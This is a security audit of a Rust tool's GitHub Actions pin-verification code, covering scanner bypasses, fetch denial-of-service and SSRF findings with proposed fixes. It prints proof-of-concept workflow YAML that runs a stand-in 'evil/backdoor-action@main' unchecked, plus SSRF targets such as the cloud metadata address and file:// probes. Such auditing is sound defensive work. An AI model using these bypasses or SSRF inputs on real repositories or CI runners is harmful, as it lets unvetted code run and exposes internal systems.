### Audit Summary — Partition `a05-workflow-pins`

The workflow pin subsystem (`src/pins/policy.rs`, `src/pins/mod.rs`) has strong structural instincts (additive multi-layer policy conjunction, refusal of symlinks, bounded file reads, fail-closed intent on YAML `uses:`, atomic lockfile writes, and same-fetch consistency between `pins.lock` and `signed-tag` checks).

However, adversarial analysis uncovered **three independent Critical complete bypasses** of the hand-rolled fail-closed GitHub Actions YAML `uses:` scanner—each allowing an attacker who submits a PR touching `.github/workflows/*.yml` to execute an unpinned, unlisted, or malicious external action in GitHub Actions while `git bolt verify pins` exits `0`—as well as **two High-severity DoS / sabotage vectors** against `fetch_and_compute` and **one Medium-severity SSRF/local-probing & credential-leak issue** in custom remote handling.

---

### PIN-01 — Complete `uses:` Verification Bypass via Case-Insensitive YAML Keys (`Uses:` / `USES:`)
- **Severity:** `Critical`
- **Class:** `Bypass`
- **Location:** `src/pins/policy.rs` — `parse_uses_after_dash` (line 570), `detect_unsupported_uses_syntax` (lines 484, 496), `contains_flow_uses_key` (line 305), `scan_flow_line` (line 477)
  ```rust
  // src/pins/policy.rs:570
  let Some(rhs) = (!in_flow).then(|| after_dash.strip_prefix("uses").and_then(|s| s.trim_start().strip_prefix(':'))).flatten() else {

  // src/pins/policy.rs:484, 496
  if stripped.strip_prefix("\"uses\"").or_else(|| stripped.strip_prefix("'uses'")).is_some_and(|rest| rest.trim_start().starts_with(':')) {
  ...
  if stripped != after_dash && stripped.strip_prefix("uses").is_some_and(|r| r.trim_start().starts_with(':')) {

  // src/pins/policy.rs:305
  if &bytes[i..i + 4] == b"uses" {

  // src/pins/policy.rs:477
  if expect_key && (followed_by_colon || could_colon_next_line) && (tok == "uses" || is_suspicious_escape) {
  ```
- **Attacker Model & Trigger:**
  Any external contributor / PR author modifying `.github/workflows/*.yml`. GitHub Actions' workflow template evaluator (`ObjectTemplating` / `MappingDefinition`) matches workflow schema property names **case-insensitively** (`StringComparer.OrdinalIgnoreCase`). A single-character case change completely evades every `uses` check in `git-bolt` (block mappings, quoted keys, anchored/tagged keys, and flow collections):
  ```yaml
  name: CI
  on: push
  jobs:
    build:
      runs-on: ubuntu-latest
      steps:
        - Uses: evil/backdoor-action@main
  ```
  (Equally works with `USES:`, `"Uses":`, `'USES':`, reusable workflow `Uses:`, or flow `{ Uses: evil/backdoor-action@main }`.)
- **Impact:**
  **Complete bypass** of `.bolt/policy`, `.bolt/pins.lock`, `signed-tag`, and `unlisted = error` enforcement for both `git bolt verify pins` (exits `0`) and `git bolt lock` (ignores the pin), across any repository relying on `git-bolt` to gate PR workflows.
- **Fix Nuances & Design Trade-offs:**
  - Compare the 4-byte ASCII prefix case-insensitively (`eq_ignore_ascii_case("uses")`) across `parse_uses_after_dash`, `detect_unsupported_uses_syntax`, `contains_flow_uses_key`, `scan_flow_line`, and `YamlBlockState::scan_line` (`key.trim().eq_ignore_ascii_case("uses")`).
  - **Trade-off (fail-closed vs. normalize):** Rejecting non-lowercase `Uses:`/`USES:` with a clear error (`write lowercase uses: owner/repo@<sha>`) is cleaner and avoids subtle ambiguity with third-party linters, whereas accepting and parsing `Uses:` avoids breaking legacy workflows that already capitalize keys. Failing closed on non-lowercase `uses` (just like quoted `"uses"`) aligns with `git-bolt`'s existing canonical-syntax stance, or accepting lowercase + rejecting mixed-case in `detect_unsupported_uses_syntax`.

---

### PIN-02 — Complete `uses:` Verification Bypass via JSON-Style Quoted Keys (`"steps":[{` / `"job":{`) Desyncing `flow_depth`
- **Severity:** `Critical`
- **Class:** `Bypass`
- **Location:** `src/pins/policy.rs` — `is_yaml_colon_sep` (lines 404–406), `split_yaml_key_value` (lines 277–300), `line_opens_flow` (lines 425–437), `strip_yaml_comment_outside_quotes` (lines 328–377)
  ```rust
  // src/pins/policy.rs:404-406
  fn is_yaml_colon_sep(bytes: &[u8], i: usize) -> bool {
      bytes[i] == b':' && (i + 1 == bytes.len() || bytes[i + 1].is_ascii_whitespace() || matches!(bytes[i + 1], b',' | b'}' | b']'))
  }
  ```
- **Attacker Model & Trigger:**
  Any PR author editing `.github/workflows/*.yml`. Because JSON is a strict subset of YAML 1.2 (§7.4.2 & §8.2.2 `[154] c-s-implicit-json-key`), a double- or single-quoted mapping key may be followed **immediately** by `:` with **no whitespace** before `[`, `{`, `"`, or `'`.
  ```yaml
  name: CI
  on: push
  jobs:
    build:
      runs-on: ubuntu-latest
      "steps":[{
        name: step1, uses: evil/backdoor-action@main
      }]
  ```
  (Also works for reusable workflow jobs via `"call-evil":{` followed by `name: ok, uses: evil/repo/.github/workflows/pwn.yml@main`.)
  Trace of `git-bolt`:
  1. On `"steps":[{`, `split_yaml_key_value` scans `"steps"`, then inspects `:` at index 7. Because `bytes[8]` is `b'['` (not whitespace, `,`, `}`, or `]`), `is_yaml_colon_sep` returns `false`, so `split_yaml_key_value` returns `None` and `line_opens_flow` returns `false`. **`self.flow_depth` stays `0`.**
  2. On the next line `name: step1, uses: evil/backdoor-action@main` (standard lowercase `uses:`!), `in_flow` is `false`, the line does not start with `uses`, `line_opens_flow` is `false`, and the line contains neither `{` nor `[`, so `contains_flow_uses_key` never runs. `scan_line` returns `Ok(None)`.
  3. **`parse_workflow_file` returns `Ok(vec![])` (exit `0`)** while GitHub Actions executes `evil/backdoor-action@main`.
  *(Related defect in the same function: `strip_yaml_comment_outside_quotes` also relies on `is_yaml_colon_sep`, so `"key":"val #"` fails to set `at_node_start = true` after `:` and truncates inside the quoted string at ` #`, causing parser desync/false rejections on valid JSON-style YAML.)*
- **Impact:**
  **Complete silent bypass** of `git bolt verify pins` and `git bolt lock` using standard lowercase `uses:` and 100% spec-compliant YAML 1.2 / JSON syntax.
- **Fix Nuances & Design Trade-offs:**
  - Notice `scan_flow_line` already had a comment acknowledging JSON-style `"key":"val"` (`if b == b':'`), proving how brittle duplicating YAML lexing rules across 4 separate functions (`strip_yaml_comment_outside_quotes`, `split_yaml_key_value`, `line_opens_flow`, `scan_flow_line`) is.
  - **Minimal fix:** Track `just_closed_quote` in `split_yaml_key_value` and `strip_yaml_comment_outside_quotes` so `:` immediately following a quoted scalar (or anywhere in `flow_depth > 0`) is always treated as a mapping separator regardless of the next byte; and treat any line containing an unquoted `{` or `[` after a key separator (or outside quotes anywhere) as opening flow.
  - **Architectural trade-off (hand-rolled scanner vs. real YAML 1.2 parser):** Every ad-hoc patch to the line-based scanner leaves risk of further YAML 1.2 edge-case divergence (e.g., `a[: [1]` in `scan_flow_line` already desyncs `flow_depth` upward because `[` is legal inside a plain block-mapping key, and `- |` sequence block scalars fail to set `block_indent`). Moving to a real, bounded YAML 1.2 parser—or rejecting all flow collections/quoted keys at top-level/step scope while keeping a strict canonical subset—dramatically shrinks the parser-differential attack surface, at the cost of either adding a parser dependency (against zero-dep goals) or rejecting valid exotic YAML.

---

### PIN-03 — Complete `uses:` Verification Bypass via UTF-8 BOM (`\u{FEFF}`) + Indented Block Scalar (`block_indent = Some(0)`)
- **Severity:** `Critical`
- **Class:** `Bypass`
- **Location:** `src/pins/policy.rs` — `validate_workflow_line_breaks` (lines 619–633), `YamlBlockState::scan_line` (lines 523–559), `strip_yaml_doc_and_properties` (lines 410–423)
  ```rust
  // src/pins/policy.rs:523-529, 546-556
  let indent = line.bytes().take_while(|&b| b == b' ').count();
  let trimmed = line.trim_start();
  if let Some(bi) = self.block_indent {
      if trimmed.is_empty() || indent > bi {
          return Ok(None);
      }
      self.block_indent = None;
  }
  ...
  let key_indent = indent + (code.len() - after_dash.len());
  if let Some((key, rhs)) = split_yaml_key_value(after_dash) {
      ...
      let val = strip_yaml_doc_and_properties(rhs);
      if is_yaml_block_scalar_header(val.trim()) {
          self.block_indent = Some(key_indent);
          return Ok(None);
      }
  ```
- **Attacker Model & Trigger:**
  Any PR author committing a UTF-8 BOM (`EF BB BF`, `\u{FEFF}`) at byte 0 of `.github/workflows/ci.yml` with an indented top-level mapping and a normal block-scalar `name: |`:
  ```yaml
  \u{FEFF}    name: |
        CI
      on: push
      jobs:
        build:
          runs-on: ubuntu-latest
          steps:
            - uses: evil/backdoor-action@main
  ```
  Trace:
  1. Per YAML 1.2 §5.2 ("Character Encodings"), a leading UTF-8 BOM is stripped before lexing, so GitHub Actions sees a valid top-level mapping at indent 4, exits `name: |` at `    on: push` (indent 4), and executes `evil/backdoor-action@main`.
  2. `validate_workflow_line_breaks` allows `\u{FEFF}` (bytes `>= 0x20`, not in `U+0085/U+2028/U+2029`).
  3. On line 1, `line.bytes().take_while(|&b| b == b' ').count()` stops at byte 0 (`0xEF`), yielding **`indent = 0`** and **`key_indent = 0`**, and sets **`self.block_indent = Some(0)`**.
  4. Every subsequent line in the entire file has `indent >= 4 > 0`, so `scan_line` returns `Ok(None)` for the **entire workflow file** without scanning a single `uses:` line!
  *(Compound flaw in `strip_yaml_doc_and_properties`: stripping `---` on a mapping value `rhs` is also invalid YAML—`---` is only a document marker at column 0, never in value position—so even a plain string `name: --- |` falsely triggers `is_yaml_block_scalar_header("|")`.)*
- **Impact:**
  **Complete silent bypass** of all pin verification for the entire workflow file (including standard lowercase `uses:` lines), exiting `0` with zero warnings.
- **Fix Nuances & Design Trade-offs:**
  - Strip or reject UTF-8 BOM (`\u{FEFF}`) in `validate_workflow_line_breaks` / `parse_workflow_file` (and reject any mid-file `\u{FEFF}` since YAML 1.2 allows BOM at document boundaries after `...`, plus reject leading non-ASCII whitespace before keys).
  - Do **not** call `strip_yaml_doc_and_properties` (specifically the `---` branch) on mapping values (`rhs`); only strip `&anchor` / `!tag` node properties on values.
  - **Trade-off:** Stripping a leading BOM on byte 0 keeps Windows-edited UTF-8-with-BOM workflows working cleanly, while rejecting any `\u{FEFF}` elsewhere in the file prevents multi-document BOM tricks.

---

### PIN-04 — Remote Fetch Amplification, Full-Repo Fallback Disk/Network DoS, Multi-Profile CPU Amplification & Evidence OOM
- **Severity:** `High`
- **Class:** `DoS-Disk-Lock` / `DoS-CPU` / `DoS-Memory`
- **Location:** `src/pins/mod.rs` — `fetch_and_compute` (lines 250–369), `ls_remote_matching_refs` (lines 215–237), `PinFetchCache` (lines 118–190), `verify_pins` / `lock_pins` (lines 541–770, 817–920)
  ```rust
  // src/pins/mod.rs:269-279
  let direct = run_temp_fetch(&real_git, tmp.path(), remote_url, shallow, false, std::slice::from_ref(&oid_hex)).map_err(BoltError::policy)?;
  if !direct.status.success() {
      let fb_specs =
          if let Some(matched) = ls_remote_matching_refs(&real_git, tmp.path(), remote_url, &oid_hex, false).ok().and_then(|v| v.into_iter().next()) {
              vec![format!("+{matched}:refs/bolt-tmp/target")]
          } else {
              vec!["refs/heads/*:refs/bolt-tmp/heads/*".into(), "refs/tags/*:refs/bolt-tmp/tags/*".into()]
          };
      let fb = run_temp_fetch(&real_git, tmp.path(), remote_url, shallow, true, &fb_specs).map_err(BoltError::policy)?;
  ```
  ```rust
  // src/pins/mod.rs:290-358
  // PinScope::Tree always computes ALL 3 profiles (b31 + v3 + H1).
  // PinScope::Commit walks the ENTIRE DAG twice (b31+H1, then v3) + tip tree twice more.
  // When sink.is_some(), commit_raw + tree_raw are retained in PinFetchCache for ALL pins (even clean ones).
  ```
- **Attacker Model & Trigger:**
  Either (a) a PR author editing `.github/workflows/*.yml` or `.bolt/pins.lock` in a repo whose CI runs `git bolt verify pins` / `git bolt lock --check`, or (b) a hostile remote server contacted during pin verification:
  1. **Fallback full-repo fetch × N amplification:** `PinFetchCache` is keyed by `(url, oid, scope)`, with no per-URL repo sharing and no cap on total workflow files or distinct pins. A PR containing 200 distinct bogus 40-hex SHAs targeting a large public GitHub repository (e.g., `torvalds/linux` or a hostile repo) causes `git-bolt` to spawn 6 concurrent worker threads (`MAX_PIN_FETCH_THREADS = 6`), each creating a fresh `/tmp/pins-fetch-*`, failing direct OID fetch, finding no ref in `ls-remote`, and **falling back to fetching EVERY branch and EVERY tag (`refs/heads/*` + `refs/tags/*`) 200 separate times** (with full history when `Commit` / `--full-history` is active, and zero timeout or pack/disk size cap). If killed by OOM or CI timeout, up to 6 multi-hundred-MB temp bare repos are stranded in `/tmp`.
  2. **Unbounded `ls-remote` stdout buffering:** `run_temp_git` uses `Command::output()`, buffering the entire stdout of `git ls-remote` in RAM. A hostile remote advertising millions of refs OOMs `git-bolt` before `fetch` even starts.
  3. **3×–4× unconditional multi-profile CPU amplification:** `fetch_and_compute` unconditionally computes `b31`, frozen `v3`, AND legacy `H1` for every pin (and for `PinScope::Commit`, traverses the entire commit DAG twice and the tip tree four times) even when `.bolt/pins.lock` is `v4` (`b31`) and `need_signed_tag == false`.
  4. **Evidence RAM accumulation:** When `--evidence-dir` is passed (`sink.is_some()`), `commit_raw` and `tree_raw` are loaded and kept in `PinFetchCache.map` for every verified pin for the entire run, even when digests match.
- **Impact:**
  Disk exhaustion (`/tmp`), network bandwidth exhaustion, CI runner hang/timeout, CPU exhaustion, or OOM crash of `git-bolt` (and stranded `/tmp/pins-fetch-*` directories on SIGKILL/OOM).
- **Fix Nuances & Design Trade-offs:**
  - **Fallback fetch vs. legacy Git servers:** The `refs/heads/*` + `refs/tags/*` fallback exists for old Git servers that do not enable `uploadpack.allowReachableSHA1InWant` when a commit is an ancestor of a branch tip (not the tip itself).
    - *Option A (recommended):* Share one ephemeral bare temp repo per `(remote_url, object_format)` (rather than per-OID), so N pins to the same remote reuse objects and do at most one fallback fetch, AND cap total distinct remote fetches per run (with a `--max-fetches` override).
    - *Option B:* Gate the wildcard `refs/heads/*` + `refs/tags/*` fallback behind a small `ls-remote` ref-count ceiling (e.g., refuse wildcard fallback when the remote advertises >N refs or for `Tree` scope where an unadvertised non-tip commit is unusual) and add a per-command timeout + bounded stdout reader for `ls-remote`.
  - **Lazy profile hashing:** Pass the required `DigestProfile` set into `fetch_and_compute` so `v4`-only runs without signed tags compute only `b31` (1× work instead of 3×–4×). Only compute `v3`/`H1` when verifying a legacy v3/v2 lockfile row or when `need_signed_tag` encounters a legacy anchor tag.
  - **On-demand evidence capture:** Since `verify_pins` / `lock_pins` already knows the expected `LockEntry` before/during verification—or if per-URL temp repos stay open until the end of the run—only read/persist `commit_raw` and `tree_raw` when a mismatch actually occurs instead of caching raw bytes for every clean pin.

---

### PIN-05 — Signed-Tag Verification Sabotage via Remote Tag Flood (`E2BIG`) or Single Malformed/Conflicting Refname
- **Severity:** `High`
- **Class:** `Sabotage` / `DoS-CPU`
- **Location:** `src/pins/mod.rs` — `fetch_and_compute` (lines 258–265), `ls_remote_matching_refs` (lines 215–237), `is_safe_remote_refname` (lines 191–203)
  ```rust
  // src/pins/mod.rs:258-265
  if need_signed_tag {
      let tag_refs = ls_remote_matching_refs(&real_git, tmp.path(), remote_url, &oid_hex, true).map_err(BoltError::policy)?;
      if !tag_refs.is_empty() {
          let specs: Vec<String> = tag_refs.iter().map(|tr| format!("+{tr}:{tr}")).collect();
          let out = run_temp_fetch(&real_git, tmp.path(), remote_url, shallow, false, &specs).map_err(BoltError::policy)?;
          ensure_git_ok(&out, &format!("git fetch tags {safe_url} ({oid_hex})")).map_err(BoltError::policy)?;
      }
  }
  ```
- **Attacker Model & Trigger:**
  A hostile remote server (or compromised mirror / contributor with tag-push privileges on a shared upstream repo) targeting a downstream consumer enforcing `signed-tag <repo>` in `.bolt/policy`:
  1. **Tag flood -> `ARG_MAX` (`E2BIG`) & GPG/SSH `verify-tag` CPU exhaustion:** Advertise thousands of lightweight or bogus tags (`refs/tags/spam-00001` .. `refs/tags/spam-50000`) all pointing to the legitimate pinned commit `oid_hex`. `ls_remote_matching_refs` collects all of them unbounded and passes all 50,000 `+refs/tags/...:refs/tags/...` arguments in a single `git fetch` invocation -> OS `execve` fails with `E2BIG` (even easier on Windows' 32 KB `CreateProcess` limit: ~400 tags suffice!). Even below `ARG_MAX`, downstream `verify_signed_anchor_tag_for_commit` must process every fetched tag pointing to `commit_oid`.
  2. **Single-ref poisoning (D/F conflict or `//` refname):** A custom hostile Git server can advertise both `refs/tags/v1` (valid signed tag) and either a D/F-conflicting `refs/tags/v1/x` or a double-slash `refs/tags/a//b` (which passes `is_safe_remote_refname` because `//`, `/.`, and `.lock/` are not checked!). Because all `tag_refs` are fetched in one atomic `git fetch` with `ensure_git_ok(...)?`, one bad ref aborts the entire fetch and permanently bricks `signed-tag` verification for the valid tag.
- **Impact:**
  Complete Denial of Service / sabotage of `git bolt verify pins` for any repo requiring `signed-tag` verification against that remote.
- **Fix Nuances & Design Trade-offs:**
  - **Annotated tags vs. lightweight tags:** Signed tags are **always** annotated tag objects, so in `git ls-remote --tags` they **always** appear as a `refs/tags/<name>^{}` peeled line (whereas lightweight tags pointing to `oid_hex` appear without `^{}`). Filtering `ls_remote_matching_refs(..., tags_only=true)` to prefer/require `^{}` lines (unless `oid_hex` itself is the tag object) immediately defeats lightweight-tag floods!
  - **Batching / `--stdin` & cap:** Cap the number of fetched candidate tags per commit (or fetch in bounded batches, ignoring individual conflicting/invalid refspecs when at least one candidate tag succeeds), and tighten `is_safe_remote_refname` to reject `//`, `/.`, and `.lock/` segments.
  - **Trade-off:** Capping candidate tags per commit could theoretically miss a legitimate signed tag if an upstream legitimately attaches hundreds of tags to one commit and sorts alphabetically past the cap; prioritizing `^{}` peeled tags + bounded-batch fetching with early exit once one valid signed anchor tag verifies avoids both false failures and `E2BIG`.

---

### PIN-06 — `--allow-custom-remotes` Opens `file://`, `ssh://`, and `http://` SSRF / Local Repo Access via Untrusted `.bolt/pins.lock` (+ Credential Leakage in Logs)
- **Severity:** `Medium`
- **Class:** `Injection` / `Bypass`
- **Location:** `src/pins/policy.rs` — `validate_remote_spec` (lines 135–153); `src/pins/mod.rs` — `verify_pins` (lines 624–652, 700, 720, 757), `lock_pins` (lines 888, 905)
  ```rust
  // src/pins/policy.rs:139-144
  if spec.starts_with("https://") || spec.starts_with("http://") || spec.starts_with("file://") || spec.starts_with("ssh://") {
      if allow_custom_remotes {
          return Ok(());
      }
      return Err(format!("refusing custom URL remote specifier {:?} (pass --allow-custom-remotes or --map to opt in)", sanitize_for_tty(spec)));
  }
  ```
- **Attacker Model & Trigger:**
  1. **Scheme broadening / SSRF & local repo probing:** Organizations using a self-hosted GitHub Enterprise / GitLab instance (`https://git.corp.internal/...`) enable `--allow-custom-remotes` in CI. Because `verify_pins` processes **all standalone entries** in `.bolt/pins.lock` (even those not referenced by any workflow file!), an external PR author can append standalone rows to `.bolt/pins.lock` using:
     - `file:///path/to/local/repo` — probes and reads local Git repositories on the CI runner filesystem (and leaks error messages/object existence via CI output);
     - `http://169.254.169.254/...` or `http://internal-service:8080/...` — triggers outbound HTTP GET requests (`info/refs?service=git-upload-pack`, following redirects) to internal network / cloud metadata endpoints;
     - `ssh://host/repo` — invokes the local `ssh` binary, potentially triggering `~/.ssh/config` `ProxyCommand`, SSH agent interaction, or outbound port scanning.
  2. **Credential redaction gap:** `fetch_and_compute` carefully redacts `userinfo@` via `redact_url_for_tty(remote_url)`, yet `task.repo` preserves raw `user:password@` (explicitly kept by `normalize_repo_key`) and is printed **unredacted** in `verified_lines` (`"  OK {}@{} <- ..."`), mismatch errors, signed-tag errors, and `parse_lockfile` conflict errors—leaking embedded tokens into CI logs.
- **Impact:**
  SSRF / internal network probing / local repository probing on CI runners that pass `--allow-custom-remotes`, and accidental token exposure in terminal/CI logs when custom URLs contain `userinfo@`.
- **Fix Nuances & Design Trade-offs:**
  - **Scheme restriction:** Under `--allow-custom-remotes`, default to `https://` only (or require an explicit `--allow-remote-prefix=https://git.corp.internal/` allowlist), gating insecure/local schemes (`http://`, `file://`, `ssh://`) behind separate explicit opt-ins or `--map` (which is CLI-controlled, not PR-controlled).
  - **Trade-off:** Existing local integration tests and air-gapped workflows often use `file://` URLs with `--allow-custom-remotes`; preferring `--map owner/repo=file:///...` for local testing and restricting PR-authored `.bolt/pins.lock` custom URLs to `https://` (or an explicit `--allow-insecure-remote-schemes` flag) preserves usability while closing the PR-driven SSRF/local-file vector.
  - **Redaction:** Pass `task.repo` through `redact_url_for_tty` whenever formatting `verified_lines` or error messages (or forbid embedded `userinfo@` in `.bolt/policy` and `.bolt/pins.lock` altogether).